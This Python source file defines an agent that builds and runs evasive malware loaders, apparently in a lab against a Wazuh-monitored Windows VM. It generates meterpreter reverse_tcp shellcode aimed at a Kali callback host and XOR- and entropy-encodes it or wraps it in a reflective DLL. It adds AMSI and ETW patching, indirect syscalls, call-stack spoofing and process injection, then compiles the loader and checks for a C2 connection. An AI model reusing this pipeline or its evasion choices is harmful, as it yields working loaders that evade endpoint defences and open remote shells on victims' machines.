"""Execution agent for building and deploying artifacts."""

import logging
import os
import time
from typing import Optional
from pathlib import Path
from jinja2 import Environment, meta, StrictUndefined

from infrastructure.artifact_builder import ArtifactBuilder
from infrastructure.build_controller import BuildController
from infrastructure.artifact_storage import ArtifactStorage
from infrastructure.deployment_service import DeploymentService
from infrastructure.shellcode_generator import ShellcodeGenerator
from schemas.state import ExecutionPlanSchema, ArtifactMetadata, CallbackResult
from config.settings import settings
from knowledge_layer.render_context import RenderContextBuilder

logger = logging.getLogger(__name__)


class ExecutionAgent:
    """Agent responsible for building, deploying, and executing artifacts."""

    def __init__(
        self,
        artifact_builder: ArtifactBuilder,
        build_controller: BuildController,
        artifact_storage: ArtifactStorage,
        deployment_service: DeploymentService,
        shellcode_generator: Optional[ShellcodeGenerator] = None,
    ):
        """
        Initialize execution agent.

        Args:
            artifact_builder: Template renderer
            build_controller: Build controller
            artifact_storage: Artifact storage
            deployment_service: Deployment service
            shellcode_generator: Shellcode generator for msfvenom
        """
        self.builder = artifact_builder
        self.build = build_controller
        self.storage = artifact_storage
        self.deploy = deployment_service
        self.shellcode_gen = shellcode_generator
        self.template_path = Path("./templates/cpp/base_slot_template.cpp.j2")  # Slot-based template
        self.tactic_repository = None  # Will be injected

    def render_slot_based_template(self, config: dict, selected_tactics: dict) -> str:
        """
        Render slot-based template with selected tactics.

        Args:
            config: Configuration parameters
            selected_tactics: Dict mapping slot -> tactic_id

        Returns:
            Rendered C++ source code
        """
        from jinja2 import Environment, FileSystemLoader

        env = Environment(loader=FileSystemLoader(str(self.template_path.parent)))
        template = env.get_template(self.template_path.name)

        # Build complete render context with RenderContextBuilder
        render_context = RenderContextBuilder.build(config, selected_tactics)

        # Load and render snippets for each slot with Jinja2 context
        slot_code = {
            "slot_1_code": "",
            "slot_2_code": "",
            "slot_3_code": "",
            "slot_4_code": "",
        }

        for slot, tactic_id in selected_tactics.items():
            if self.tactic_repository and tactic_id in self.tactic_repository.snippets:
                snippet_raw = self.tactic_repository.snippets[tactic_id]
                # Render snippet with Jinja2 context
                snippet_template = env.from_string(snippet_raw)
                snippet_rendered = snippet_template.render(**render_context)
                slot_code[f"{slot}_code"] = snippet_rendered
                logger.info(f"Loaded and rendered snippet for {slot}: {tactic_id}")
                logger.debug(f"Snippet raw (first 200 chars): {snippet_raw[:200]}")
                logger.debug(f"Snippet rendered (first 200 chars): {snippet_rendered[:200]}")

        # Render template
        source_code = template.render(
            slot_1_code=slot_code["slot_1_code"],
            slot_2_code=slot_code["slot_2_code"],
            slot_3_code=slot_code["slot_3_code"],
            slot_4_code=slot_code["slot_4_code"],
            **render_context
        )

        return source_code

    @staticmethod
    def _entropy_encode(data: bytes, buff_size: int = 4, null_bytes: int = 2) -> bytes:
        """Split shellcode into chunks and insert low-entropy padding null bytes."""
        encoded = bytearray()
        for i in range(0, len(data), buff_size):
            chunk = data[i:i + buff_size]
            encoded.extend(chunk)
            encoded.extend([0x00] * null_bytes)
        return bytes(encoded)

    def _build_reflective_payload(self, config_dict: dict, raw_shellcode: bytes, iteration: int) -> dict:
        """
        SLOT_4_05 real reflective DLL: wrap raw shellcode in a minimal PE DLL,
        compile it on the Windows VM (/LD /NODEFAULTLIB -> zero imports),
        download the DLL bytes, then run them through the SAME slot-1
        transform pipeline (entropy + XOR) so slot4 receives a PE image.

        Returns updated config_dict with shellcode_hex = transformed DLL bytes.
        Raises on build/download failure (caller falls back to PIC path).
        """
        from jinja2 import Environment, FileSystemLoader
        from pathlib import Path

        logger.info("SLOT_4_05 reflective DLL: building PE wrapper on VM")

        payload_array = ", ".join(f"0x{b:02x}" for b in raw_shellcode)
        dll_template_path = Path("./templates/dll/reflective_payload.cpp.j2")
        env = Environment(loader=FileSystemLoader(str(dll_template_path.parent)))
        dll_source = env.get_template(dll_template_path.name).render(payload_array=payload_array)

        remote_src = self.deploy.upload_source_code(dll_source, f"reflective_iter_{iteration}.cpp")
        remote_dll = rf"C:\AgentWorkspace\bin\reflective_iter_{iteration}.dll"

        build_result = self.build.compile_msvc_x64(
            remote_source_path=remote_src,
            remote_output_exe=remote_dll,
            extra_compile_flags=["/LD", "/GS-", "/guard:cf-"],
            extra_libs=["/NODEFAULTLIB", "/ENTRY:ReflectiveEntry"],
            link_default_libs=False,
        )
        if not build_result.success:
            raise RuntimeError(f"Reflective DLL build failed: {build_result.compiler_output}")

        local_dll = f"./artifacts/reflective_iter_{iteration}.dll"
        self.deploy.download_binary(remote_dll, local_dll)
        dll_bytes = Path(local_dll).read_bytes()
        if len(dll_bytes) < 0x100 or dll_bytes[:2] != b"MZ":
            raise RuntimeError(f"Downloaded reflective DLL invalid ({len(dll_bytes)} bytes)")
        logger.info(f"Reflective DLL built: {len(dll_bytes)} bytes")

        # Run DLL bytes through the same transform chain slot-1 expects:
        # entropy encode (SLOT_1_02) -> XOR (unless raw baseline)
        work = dll_bytes
        if config_dict.get("entropy_encoded"):
            work = self._entropy_encode(
                work,
                buff_size=int(config_dict.get("buff_size") or 4),
                null_bytes=int(config_dict.get("null_bytes") or 2),
            )
        xor_key = config_dict.get("shellcode_xor_key")
        if xor_key:
            work = bytes(b ^ xor_key for b in work)

        hex_array = ", ".join(f"0x{b:02x}" for b in work)
        config_dict["shellcode_hex"] = hex_array
        config_dict["original_shellcode_size"] = len(dll_bytes)
        config_dict["payload_format"] = "reflective_dll"
        config_dict["reflective_dll_size"] = len(dll_bytes)
        return config_dict

    async def render_and_build(self, plan: ExecutionPlanSchema, iteration: int = 1) -> tuple[ArtifactMetadata, str, str]:
        """
        Build step: Render template, upload source to Windows VM, compile with MSVC, and download artifacts.

        Args:
            plan: Execution plan with configuration
            iteration: Iteration number for file naming

        Returns:
            Tuple of (artifact metadata, remote_exe_path, build output)

        Raises:
            RuntimeError: If build fails
        """
        logger.info("Starting build phase (render and compile)")

        # Step 0: Execution chain is now "meterpreter_chain" (hardcoded in workflow)
        execution_chain = plan.execution_chain
        logger.info(f"Execution chain: {execution_chain}")

        plan_cfg = plan.config.model_dump()
        slot_1_tactic = plan_cfg.get("slot_1_tactic", "")
        # SLOT_1_00_raw (raw baseline) and SLOT_1_01 (Resource Obfuscation only,
        # without XOR as specified in tactics.json) leave shellcode unencrypted;
        # SLOT_1_02, SLOT_1_03, and SLOT_1_04 apply XOR encryption.
        is_unencrypted_slot1 = slot_1_tactic in ("SLOT_1_00_raw", "SLOT_1_01")
        chosen_buff_size = int(plan_cfg.get("buff_size") or plan_cfg.get("static_profile", {}).get("buff_size") or 4)
        chosen_null_bytes = int(plan_cfg.get("null_bytes") or plan_cfg.get("static_profile", {}).get("null_bytes") or 2)

        # Step 1: Generate shellcode only on first iteration, then reuse
        shellcode_hex = None
        shellcode_xor_key = None
        from pathlib import Path
        import json
        import random
        shellcode_path = Path("./artifacts/shellcode.bin")
        metadata_path = Path("./artifacts/shellcode_meta.json")

        # Check if shellcode already exists (generated in previous iteration)
        should_regenerate = False
        if shellcode_path.exists() and metadata_path.exists():
            logger.info(f"Reusing existing shellcode from: {shellcode_path}")
            shellcode_bytes = shellcode_path.read_bytes()
            logger.info(f"Loaded shellcode: {len(shellcode_bytes)} bytes")

            # Load metadata (xor_key, entropy_encoded flag)
            metadata = json.loads(metadata_path.read_text())
            shellcode_xor_key = metadata.get("xor_key")
            entropy_encoded = metadata.get("entropy_encoded", False)
            original_size = metadata.get("original_size", len(shellcode_bytes))

            # If cached shellcode was unencrypted (baseline), assign fresh XOR key when evading
            if not is_unencrypted_slot1 and (shellcode_xor_key is None or not isinstance(shellcode_xor_key, int) or shellcode_xor_key < 1):
                shellcode_xor_key = random.randint(1, 255)
                metadata["xor_key"] = shellcode_xor_key
                metadata_path.write_text(json.dumps(metadata))
                logger.info(f"Assigned new XOR key 0x{shellcode_xor_key:02x} for reused raw shellcode")
            else:
                logger.info(f"Loaded metadata: xor_key={shellcode_xor_key}, entropy_encoded={entropy_encoded}, original_size={original_size}")

            # Sync entropy encoding flag with current tactic (re-encode directly from raw shellcode_bytes)
            entropy_encoded = (slot_1_tactic == "SLOT_1_02")

            if not should_regenerate:
                if entropy_encoded:
                    entropy_encoded_bytes = self._entropy_encode(
                        shellcode_bytes, buff_size=chosen_buff_size, null_bytes=chosen_null_bytes
                    )
                    logger.info(
                        f"Applied entropy encoding (buff_size={chosen_buff_size}, null_bytes={chosen_null_bytes}): "
                        f"{len(shellcode_bytes)} -> {len(entropy_encoded_bytes)} bytes"
                    )
                else:
                    entropy_encoded_bytes = shellcode_bytes

                if not is_unencrypted_slot1 and shellcode_xor_key:
                    encrypted_bytes = bytes([b ^ shellcode_xor_key for b in entropy_encoded_bytes])
                    logger.info(f"Re-applied XOR encryption with key: 0x{shellcode_xor_key:02x}")
                else:
                    encrypted_bytes = entropy_encoded_bytes
                    shellcode_xor_key = None

                # Convert to hex array format for embedding
                shellcode_hex = encrypted_bytes.hex()
                hex_array = ", ".join([f"0x{shellcode_hex[i:i+2]}" for i in range(0, len(shellcode_hex), 2)])

                # Initialize config_dict when reusing shellcode
                config_dict = dict(plan_cfg)
                config_dict["shellcode_hex"] = hex_array
                config_dict["shellcode_xor_key"] = shellcode_xor_key
                config_dict["entropy_encoded"] = entropy_encoded
                config_dict["original_shellcode_size"] = original_size

        if should_regenerate or (not shellcode_path.exists() and execution_chain == "meterpreter_chain" and self.shellcode_gen):
            logger.info("First iteration: Generating shellcode with msfvenom on Kali")
            try:
                # Generate shellcode on Kali first
                shellcode_bytes = self.shellcode_gen.generate_shellcode(
                    payload="windows/x64/meterpreter/reverse_tcp",
                    lhost=settings.KALI_HOST,
                    lport=settings.KALI_PORT,
                    format="raw",
                    output_file="/tmp/shellcode.bin",
                    force_regenerate=True
                )

                # Save to local file for reuse
                shellcode_path = Path("./artifacts/shellcode.bin")
                shellcode_path.parent.mkdir(parents=True, exist_ok=True)
                shellcode_path.write_bytes(shellcode_bytes)
                logger.info(f"Shellcode saved locally: {shellcode_path}")
                logger.info(f"Slot 1 tactic: {slot_1_tactic}")

                # Only apply entropy encoding for SLOT_1_02 (Entropy Reduction)
                if slot_1_tactic == "SLOT_1_02":
                    entropy_encoded_bytes = self._entropy_encode(
                        shellcode_bytes, buff_size=chosen_buff_size, null_bytes=chosen_null_bytes
                    )
                    logger.info(
                        f"Applied entropy encoding for SLOT_1_02 (buff_size={chosen_buff_size}): "
                        f"{len(shellcode_bytes)} -> {len(entropy_encoded_bytes)} bytes"
                    )
                    entropy_flag = True
                else:
                    entropy_encoded_bytes = shellcode_bytes
                    logger.info(f"Skipped entropy encoding (not SLOT_1_02): {len(shellcode_bytes)} bytes")
                    entropy_flag = False

                # XOR encrypt shellcode with random key unless running unencrypted Slot 1 tactic (SLOT_1_00_raw / SLOT_1_01)
                if is_unencrypted_slot1:
                    shellcode_xor_key = None
                    encrypted_bytes = entropy_encoded_bytes
                    logger.info(f"Unencrypted Slot 1 mode ({slot_1_tactic}): leaving shellcode unencrypted")
                else:
                    shellcode_xor_key = random.randint(1, 255)
                    encrypted_bytes = bytes([b ^ shellcode_xor_key for b in entropy_encoded_bytes])
                    logger.info(f"Shellcode XOR encrypted with key: 0x{shellcode_xor_key:02x}")
                shellcode_hex = encrypted_bytes.hex()

                # Convert hex string to C++ array format (0x00, 0x01, ...)
                hex_array = ", ".join([f"0x{shellcode_hex[i:i+2]}" for i in range(0, len(shellcode_hex), 2)])

                logger.info(f"Shellcode generated: {shellcode_path} ({len(shellcode_bytes)} bytes)")
                logger.info(f"Shellcode entropy encoded: {len(shellcode_bytes)} -> {len(entropy_encoded_bytes)} bytes")
                logger.info(f"Shellcode hex for embedding: {len(shellcode_hex)} chars")

                # Update config with shellcode hex, XOR key, and entropy flag
                config_dict = dict(plan_cfg)
                config_dict["shellcode_hex"] = hex_array  # C++ array format
                config_dict["shellcode_xor_key"] = shellcode_xor_key
                config_dict["entropy_encoded"] = entropy_flag
                config_dict["original_shellcode_size"] = len(shellcode_bytes)

                # Save metadata for reuse in future iterations
                metadata = {
                    "xor_key": shellcode_xor_key,
                    "entropy_encoded": entropy_flag,
                    "original_size": len(shellcode_bytes)
                }
                metadata_path.write_text(json.dumps(metadata))
                logger.info(f"Shellcode metadata saved: {metadata_path}")
            except Exception as e:
                logger.error(f"Failed to generate shellcode: {e}")
                config_dict = dict(plan_cfg)
                config_dict["shellcode_hex"] = None
                config_dict["shellcode_xor_key"] = None
        else:
            # Only set config_dict if not already set by reuse path
            if "config_dict" not in locals():
                config_dict = dict(plan_cfg)
                config_dict["shellcode_hex"] = None
                config_dict["shellcode_xor_key"] = None

        # Step 1.5: SLOT_4_05 reflective DLL — wrap raw shellcode in a PE DLL
        # and re-point shellcode_hex at the transformed DLL bytes.
        if (config_dict.get("slot_4_tactic") == "SLOT_4_05"
                and config_dict.get("payload_format", "reflective_dll") != "raw"
                and settings.MODE != "dry-run"):
            try:
                if "shellcode_bytes" not in locals() or shellcode_bytes is None:
                    shellcode_bytes = shellcode_path.read_bytes()
                config_dict = self._build_reflective_payload(config_dict, shellcode_bytes, iteration)
            except Exception as e:
                logger.error(f"Reflective DLL build failed, falling back to PIC path: {e}")
                config_dict["payload_format"] = "raw"

        # Step 2: Inject Kali IP/Port into config for callback
        config_dict["kali_host"] = settings.KALI_HOST
        config_dict["kali_port"] = settings.KALI_PORT
        logger.info(f"Injected Kali callback: {settings.KALI_HOST}:{settings.KALI_PORT}")

        # Step 2.5: Flatten profile fields for template access
        if "dynamic_profile" in config_dict:
            dp = config_dict["dynamic_profile"]
            config_dict["target_process"] = dp.get("target_process") or "RuntimeBroker.exe"
            config_dict["target_exe"] = dp.get("target_exe") or config_dict["target_process"]
            # SLOT_4_06 trampoline stomp only supports ucrtbase.dll!_o__Getdays
            config_dict["target_dll"] = dp.get("target_dll") or "ucrtbase.dll"
            config_dict["benign_dll"] = dp.get("benign_dll") or "kernel32.dll"
            config_dict["injection_method"] = dp.get("injection_method") or "remote_thread"
            config_dict["syscall_method"] = dp.get("syscall_method") or "indirect"

        if "supporting_profile" in config_dict:
            sp = config_dict["supporting_profile"]
            config_dict["amsi_mode"] = sp.get("amsi_mode") or "patch_amsiscanbuffer"
            config_dict["etw_mode"] = sp.get("etw_mode") or "patch_etweventwrite"
            config_dict["patch_method"] = sp.get("patch_method") or "inline_patch"

        if "static_profile" in config_dict:
            st = config_dict["static_profile"]
            config_dict["encryption_algo"] = st.get("encryption_algo") or "xor"
            config_dict["api_hashing_algo"] = st.get("api_hashing_algo") or "djb2"
            config_dict["packing_method"] = st.get("packing_method") or "none"

        # Defaults for params not mapped to profile
        config_dict.setdefault("resource_id", 101)
        config_dict.setdefault("sleep_duration", 5)

        # Set resource_obfuscation flag for resource-based tactics
        slot_1_tactic = config_dict.get("slot_1_tactic", "")
        config_dict["resource_obfuscation"] = slot_1_tactic in ["SLOT_1_01", "SLOT_1_04"]

        # Preserve UCB/LLM-chosen entropy parameters instead of overwriting with hardcoded 4/2
        config_dict["buff_size"] = chosen_buff_size
        config_dict["null_bytes"] = chosen_null_bytes

        # Generate .rc file for resource-based tactics (every iteration if resource_obfuscation=True)
        resource_file_path = None
        remote_resource_rc_path = None
        if config_dict["resource_obfuscation"] and config_dict.get("shellcode_hex"):
            from infrastructure.artifact_builder import generate_resource_file
            resource_id = config_dict.get("resource_id", 101)
            shellcode_hex = config_dict.get("shellcode_hex", "")
            shellcode_bytes = bytes.fromhex(shellcode_hex.replace(", ", "").replace("0x", ""))
            try:
                resource_file_path = generate_resource_file(shellcode_bytes, resource_id)
                logger.info(f"Generated resource file: {resource_file_path}")

                if settings.MODE != "dry-run" and hasattr(self.deploy, "create_remote_directory") and hasattr(self.deploy, "upload_binary"):
                    remote_rc_dir = r"C:\AgentWorkspace\resources"
                    self.deploy.create_remote_directory(remote_rc_dir)
                    logger.info(f"Ensured remote directory exists: {remote_rc_dir}")

                    remote_rc_path = f"{remote_rc_dir}\\shellcode.rc"
                    self.deploy.upload_binary(resource_file_path, remote_rc_path)

                    bin_file_path = resource_file_path.replace(".rc", ".bin")
                    remote_bin_path = f"{remote_rc_dir}\\shellcode.bin"
                    self.deploy.upload_binary(bin_file_path, remote_bin_path)

                    remote_resource_rc_path = remote_rc_path
                    logger.info(f"Uploaded resource files to VM: {remote_rc_path}, {remote_bin_path}")
            except Exception as e:
                logger.error(f"Failed to generate/upload resource file: {e}")
                config_dict["resource_obfuscation"] = False

        # Step 3: Render component templates
        logger.info("Rendering component templates")
        
        # Log config for debugging
        logger.info(f"Config keys: {list(config_dict.keys())}")
        if "static_profile" in config_dict:
            logger.info(f"Static profile: {config_dict['static_profile']}")
        if "dynamic_profile" in config_dict:
            logger.info(f"Dynamic profile: {config_dict['dynamic_profile']}")
        if "supporting_profile" in config_dict:
            logger.info(f"Supporting profile: {config_dict['supporting_profile']}")
        
        # Add dynamic_profile if not present (for injection_method, target_process, etc.)
        if "dynamic_profile" not in config_dict:
            config_dict["dynamic_profile"] = {
                "injection_method": config_dict.get("injection_method", "remote_thread"),
                "target_process": config_dict.get("target_process", "RuntimeBroker.exe"),
                "benign_dll": config_dict.get("benign_dll", "kernel32.dll"),
                "syscall_method": config_dict.get("syscall_method", "indirect"),
                "ssn_resolution": config_dict.get("ssn_resolution", "hells_gate"),
                "call_stack_spoof": config_dict.get("call_stack_spoof", "disabled")
            }

        # Add supporting_profile if not present (for amsi_mode, etw_mode, etc.)
        if "supporting_profile" not in config_dict:
            config_dict["supporting_profile"] = {
                "amsi_mode": config_dict.get("amsi_mode", "patch_amsiscanbuffer"),
                "patch_method": config_dict.get("patch_method", "inline_patch"),
                "target_dll": config_dict.get("target_dll", "amsi.dll"),
                "etw_mode": config_dict.get("etw_mode", "patch_etweventwrite"),
                "etw_target_dll": config_dict.get("etw_target_dll", "ntdll.dll"),
                "target_provider": config_dict.get("target_provider", "Microsoft-Windows-Threat-Intelligence")
            }
        
        # Add static_profile if not present (for api_hashing_algo, encryption_algo, padding_size)
        if "static_profile" not in config_dict:
            config_dict["static_profile"] = {
                "api_hashing_algo": config_dict.get("api_hashing_algo", "djb2"),
                "encryption_algo": config_dict.get("encryption_algo", "xor"),
                "padding_size_kb": config_dict.get("padding_size_kb", 16)
            }

        # Render slot-based template with selected tactics
        logger.info("Rendering slot-based template")
        selected_tactics = {
            "slot_1": config_dict.get("slot_1_tactic", "SLOT_1_01"),
            "slot_2": config_dict.get("slot_2_tactic", "SLOT_2_01"),
            "slot_3": config_dict.get("slot_3_tactic", "SLOT_3_01"),
            "slot_4": config_dict.get("slot_4_tactic", "SLOT_4_01"),
        }
        # Debug: Log selected_tactics
        logger.info(f"DEBUG: selected_tactics = {selected_tactics}")
        source_code = self.render_slot_based_template(config_dict, selected_tactics)

        # Step 5: Save source locally (for debugging)
        try:
            source_path = self.builder.save_source(source_code)
            logger.info(f"Saved source to: {source_path}")
        except AttributeError:
            # builder.save_source might not exist, use local save
            import os
            os.makedirs("./artifacts", exist_ok=True)
            source_path = "./artifacts/loader.cpp"
            with open(source_path, "w") as f:
                f.write(source_code)
            logger.info(f"Saved source to: {source_path}")

        # Step 6: Deploy source to Windows VM
        logger.info("Deploying source to Windows VM")
        remote_source_path = self.deploy.upload_source_code(
            source_code,
            f"payload_iter_{iteration}.cpp"
        )
        logger.info(f"Source deployed to: {remote_source_path}")

        # Step 7: Build artifact on Windows VM
        logger.info("Building artifact on Windows VM with MSVC")
        remote_exe_path = r"C:\AgentWorkspace\bin\payload_iter_{}.exe".format(iteration)

        # Extract packing method from config
        packing_method = config_dict.get("static_profile", {}).get("packing_method", "none")
        anti_debug = config_dict.get("static_profile", {}).get("anti_debug", "disabled") == "enabled"

        # WATF_DEBUG stays ON by default: scoring/status classifier parses
        # checkpoint stdout. Set watf_debug=false in config for a clean IAT
        # build (no printf/fopen/GetTempPathA/Sleep(500)).
        extra_flags = []
        if config_dict.get("watf_debug") is False:
            extra_flags.append("/DWATF_DEBUG=0")

        # SLOT_3_02 builds its own direct-syscall stubs in-template (Hell's Gate +
        # Halo's Gate) - SysWhispers2 obj linking is no longer required.
        use_syswhispers2 = False

        # Check if slot_3 uses Call Stack Spoofing (need desync_spoofer.obj via ml64)
        slot_3_tactic = selected_tactics.get("slot_3") or config_dict.get("slot_3_tactic", "")
        use_call_stack_spoof = slot_3_tactic == "SLOT_3_04"
        if use_call_stack_spoof:
            logger.info(f"Slot 3 uses Call Stack Spoofing ({slot_3_tactic}), linking with desync_spoofer.obj")

        build_result = self.build.compile_msvc_x64(
            remote_source_path=remote_source_path,
            remote_output_exe=remote_exe_path,
            apply_packing=packing_method if packing_method != "none" else None,
            anti_debug=anti_debug,
            use_syswhispers2=use_syswhispers2,
            use_call_stack_spoof=use_call_stack_spoof,
            resource_file_path=remote_resource_rc_path,
            extra_compile_flags=extra_flags or None
        )

        if not build_result.success:
            logger.error(f"Build failed: {build_result.compiler_output}")
            raise RuntimeError(f"Build failed: {build_result.compiler_output}")

        logger.info("Build successful on Windows VM")

        # Wait 2 seconds for file handles to release (MSVC compiler delay)
        import time
        time.sleep(2)

        # Step 7b: Download all artifacts from Windows VM to local artifacts and Host (live mode only)
        sha256_hash = "N/A"
        file_size = 0
        local_exe_path_str = build_result.executable_path

        if settings.MODE != "dry-run":
            # 1. Tải trực tiếp binary .exe về thư mục artifacts/built trên server qua SFTP
            try:
                local_built_dir = Path("./artifacts/built")
                local_built_dir.mkdir(parents=True, exist_ok=True)
                local_exe = local_built_dir / f"payload_iter_{iteration}.exe"
                self.deploy.download_artifact(remote_exe_path, str(local_exe))
                if local_exe.is_file():
                    file_size = local_exe.stat().st_size
                    import hashlib
                    sha256_hash = hashlib.sha256(local_exe.read_bytes()).hexdigest()
                    local_exe_path_str = str(local_exe)
                    logger.info(f"Đã tải tệp thực thi .exe về server: {local_exe} ({file_size} bytes, SHA256={sha256_hash})")

                # Lưu đồng thời mã nguồn .cpp tương ứng vào artifacts/built
                with open(local_built_dir / f"payload_iter_{iteration}.cpp", "w", encoding="utf-8") as f:
                    f.write(source_code)
                with open(local_built_dir / "loader.cpp", "w", encoding="utf-8") as f:
                    f.write(source_code)
            except Exception as e:
                logger.warning(f"Tải tệp thực thi qua SFTP thất bại (không ảnh hưởng build): {e}")

            # 2. Tải bản sao sang máy Host Windows qua vmrun SSH
            try:
                from infrastructure.host_artifact_downloader import HostArtifactDownloader
                downloader = HostArtifactDownloader()
                downloaded_files = downloader.download_all_artifacts(iteration, include_exe=True)
                logger.info(f"All artifacts downloaded to local Windows Host: {downloaded_files}")
            except Exception as e:
                logger.warning(f"Failed to download artifacts to local Windows Host (non-critical): {e}")

        # Step 9: Compute metadata (with actual binary stats if downloaded)
        metadata = ArtifactMetadata(
            artifact_id=build_result.executable_path.split("\\")[-1][:16],
            source_path=source_path,
            binary_path=local_exe_path_str,
            sha256=sha256_hash,
            file_size_bytes=file_size,
            text_entropy=0.0,
            rsrc_entropy=0.0,
            compile_success=True,
            compiler_stderr=build_result.compiler_output,
        )

        return metadata, remote_exe_path, build_result.compiler_output

    def deploy_artifact(self, remote_exe_path: str) -> float:
        """
        Step 4: Deploy - sync time, restart Wazuh Agent on Windows VM, and return baseline timestamp.

        Args:
            remote_exe_path: Remote executable path on Windows VM

        Returns:
            timestamp_start (epoch seconds)
        """
        logger.info("Starting deploy phase: syncing time and restarting Wazuh Agent on Windows VM")
        try:
            if hasattr(self.deploy, "execute_powershell_command"):
                prep_commands = [
                    "Start-Service -Name 'w32time' -ErrorAction SilentlyContinue; w32tm /resync /force 2>$null; exit 0",
                    "if (Get-Service -Name 'WazuhSvc' -ErrorAction SilentlyContinue) { Restart-Service -Name 'WazuhSvc' -Force -ErrorAction SilentlyContinue }; exit 0",
                    "Start-Sleep -Seconds 10"
                ]
                for cmd in prep_commands:
                    logger.info(f"Running prep command: {cmd}")
                    self.deploy.execute_powershell_command(cmd)
                logger.info("Wazuh Agent restarted and time synced successfully")
        except Exception as e:
            logger.warning(f"Failed to restart Wazuh Agent (non-critical): {e}")

        timestamp_start = time.time()
        logger.info(f"Deployment complete. Telemetry baseline timestamp: {timestamp_start}")
        return timestamp_start

    async def execute_artifact(self, remote_exe_path: str) -> CallbackResult:
        """
        Step 5: Execute artifact on Windows VM and check preliminary callback.

        Args:
            remote_exe_path: Remote executable path on Windows VM

        Returns:
            CallbackResult with host_telemetry attached
        """
        logger.info(f"Executing artifact on Windows VM: {remote_exe_path}")
        exec_result = self.deploy.execute_remote_binary(remote_exe_path)
        logger.info(
            f"Execution result: status={exec_result.get('status')}, "
            f"exit_code={exec_result.get('exit_code')}, "
            f"process_alive={exec_result.get('process_alive', False)}, "
            f"socket_connected={exec_result.get('socket_connected', False)}"
        )

        # Determine execution status based on host telemetry
        execution_status = "unknown"
        target_exit = exec_result.get('exit_code', -1)
        is_alive = exec_result.get('process_alive', False)
        socket_connected = exec_result.get('socket_connected', False)

        if is_alive and target_exit == -1 and socket_connected:
            execution_status = "running"
            logger.info("Process alive and socket connected -> Successful C2 connection.")
        elif is_alive and target_exit == -1 and not socket_connected:
            execution_status = "running"
            logger.warning("Process still running but NO C2 socket -> Likely hung or blocked.")
        elif target_exit != 0:
            execution_status = "runtime_error"
            logger.warning(f"Process actually crashed with exit code {target_exit}")
        elif not is_alive:
            execution_status = "process_terminated"
            logger.warning("Process terminated immediately (possible AV quarantine)")
        elif not socket_connected:
            execution_status = "network_failed"
            logger.warning("Process alive but no socket connection to Kali")
        else:
            execution_status = "executed_successfully"
            logger.info("Process executed successfully with socket connection")

        # Create CallbackResult with host telemetry attached
        callback_received = exec_result.get('socket_connected', False)
        callback_result = CallbackResult(received=callback_received, latency_ms=0)
        callback_result.host_telemetry = {
            'exit_code': exec_result.get('exit_code'),
            'stdout': exec_result.get('stdout'),
            'stderr': exec_result.get('stderr'),
            'process_alive': exec_result.get('process_alive'),
            'socket_connected': exec_result.get('socket_connected'),
            'duration_sec': exec_result.get('duration_sec', 0.0),
            'first_ts': exec_result.get('first_ts'),
            'states_seen': exec_result.get('states_seen', '')
        }
        logger.info(f"Callback result: received={callback_result.received} (preliminary based on socket check, to be verified via Wazuh)")
        logger.info(f"Host telemetry: exit_code={callback_result.host_telemetry['exit_code']}, process_alive={callback_result.host_telemetry['process_alive']}, socket_connected={callback_result.host_telemetry['socket_connected']}")

        return callback_result

    async def execute_plan(self, plan: ExecutionPlanSchema, iteration: int = 1) -> tuple[ArtifactMetadata, CallbackResult, str]:
        """
        Execute full plan: build, deploy, and execute artifact (backward-compatible wrapper).

        Args:
            plan: Execution plan with configuration
            iteration: Iteration number for file naming

        Returns:
            Tuple of (artifact metadata, callback result, build output)
        """
        metadata, remote_exe_path, build_output = await self.render_and_build(plan, iteration)
        self.deploy_artifact(remote_exe_path)
        callback_result = await self.execute_artifact(remote_exe_path)
        return metadata, callback_result, build_output
